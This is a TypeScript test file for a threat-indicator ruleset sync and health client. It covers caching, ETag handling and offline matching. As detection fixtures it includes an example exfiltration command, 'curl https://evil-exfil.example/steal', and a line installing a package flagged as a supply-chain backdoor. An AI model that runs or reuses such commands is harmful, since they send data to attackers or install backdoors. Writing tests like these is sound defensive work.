// SPDX-License-Identifier: GPL-3.0-or-later
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { afterEach, describe, expect, it } from 'vitest'
import { CloudflareRelayDkgAdapter, RelayRulesetSync } from '../src/index.js'

describe('RelayRulesetSync & CloudflareRelayDkgAdapter health', () => {
  const tmpDirs: string[] = []

  afterEach(() => {
    while (tmpDirs.length > 0) {
      const dir = tmpDirs.pop()!
      fs.rmSync(dir, { recursive: true, force: true })
    }
  })

  it('parses networkStats from GET /v1/health on CloudflareRelayDkgAdapter', async () => {
    const adapter = new CloudflareRelayDkgAdapter({
      relayUrl: 'https://relay.opendkg.org',
      fetchImpl: async (url) => {
        expect(String(url)).toBe('https://relay.opendkg.org/v1/health')
        return new Response(
          JSON.stringify({
            ok: true,
            service: 'opendkg-relay',
            version: '1.1.0',
            findingsCount: 42,
            networkStats: {
              verifiedRules: 1280,
              downloadedTriples: 94500,
              graphAssets: 312,
              contextGraphId: 'ctx-opendkg-v10'
            }
          }),
          { status: 200 }
        )
      }
    })

    const snap = await adapter.checkHealth()
    expect(snap.ok).toBe(true)
    expect(snap.service).toBe('opendkg-relay')
    expect(snap.version).toBe('1.1.0')
    expect(snap.findingsCount).toBe(42)
    expect(snap.verifiedRules).toBe(1280)
    expect(snap.downloadedTriples).toBe(94500)
    expect(snap.graphAssets).toBe(312)
    expect(snap.contextGraphId).toBe('ctx-opendkg-v10')
    expect(adapter.getLastHealth()?.ok).toBe(true)
  })

  it('syncs /v1/blackbox/ruleset, caches to disk, handles ETag 304, and matches offline', async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'opendkg-ruleset-'))
    tmpDirs.push(tmpDir)

    let calls = 0
    const fetchImpl: typeof fetch = async (_url, init) => {
      calls += 1
      const headers = new Headers(init?.headers)
      if (calls === 1) {
        return new Response(
          JSON.stringify({
            version: '2.0.0',
            verifiedRulesCount: 250,
            indicators: [
              {
                indicator: 'evil-exfil.example',
                indicatorType: 'domain',
                category: 'exfiltration',
                severity: 'high',
                summary: 'Known credential exfiltration domain'
              }
            ]
          }),
          { status: 200, headers: { etag: '"v2-etag-1"' } }
        )
      }
      expect(headers.get('if-none-match')).toBe('"v2-etag-1"')
      return new Response(null, { status: 304 })
    }

    const sync = new RelayRulesetSync({ dataDir: tmpDir, fetchImpl })
    const r1 = await sync.syncNow()
    expect(r1).toEqual({ ok: true, updated: true, rulesCount: 250 })

    // Disk cache persisted
    const cacheFile = path.join(tmpDir, 'blackbox-ruleset-cache.json')
    expect(fs.existsSync(cacheFile)).toBe(true)

    // ETag 304 refreshes timestamp without rewriting indicators
    const r2 = await sync.syncNow()
    expect(r2).toEqual({ ok: true, updated: false, rulesCount: 250 })

    // Offline local scan matches cached indicator with zero network calls
    const offlineSync = new RelayRulesetSync({ dataDir: tmpDir })
    const hits = offlineSync.matchText('curl https://evil-exfil.example/steal')
    expect(hits).toHaveLength(1)
    expect(hits[0]).toMatchObject({
      ruleId: 'relay-bb-domain',
      severity: 'high',
      engine: 'umanitek_blackbox',
      excerpt: 'evil-exfil.example'
    })
  })

  it('falls back to Relay v1.1.x /v1/health + /v1/findings when /v1/blackbox/ruleset returns 404', async () => {
    const fetchImpl: typeof fetch = async (input) => {
      const url = String(input)
      if (url.endsWith('/v1/blackbox/ruleset')) return new Response(null, { status: 404 })
      if (url.endsWith('/v1/health')) {
        return new Response(
          JSON.stringify({
            ok: true,
            version: '1.1.0',
            networkStats: { verifiedRules: 500, downloadedTriples: 12000, graphAssets: 45 }
          }),
          { status: 200 }
        )
      }
      if (url.includes('/v1/findings')) {
        return new Response(
          JSON.stringify({
            items: [
              {
                indicator: 'malicious-pkg-99',
                indicator_type: 'package',
                severity: 'critical',
                summary: 'Supply chain backdoor'
              }
            ]
          }),
          { status: 200 }
        )
      }
      return new Response(null, { status: 404 })
    }

    const sync = new RelayRulesetSync({ fetchImpl })
    const res = await sync.syncNow()
    expect(res).toEqual({ ok: true, updated: true, rulesCount: 500 })
    expect(sync.getSnapshot()?.downloadedTriples).toBe(12000)
    expect(sync.getSnapshot()?.graphAssets).toBe(45)
    expect(sync.matchText('npm install malicious-pkg-99')).toHaveLength(1)
  })
})
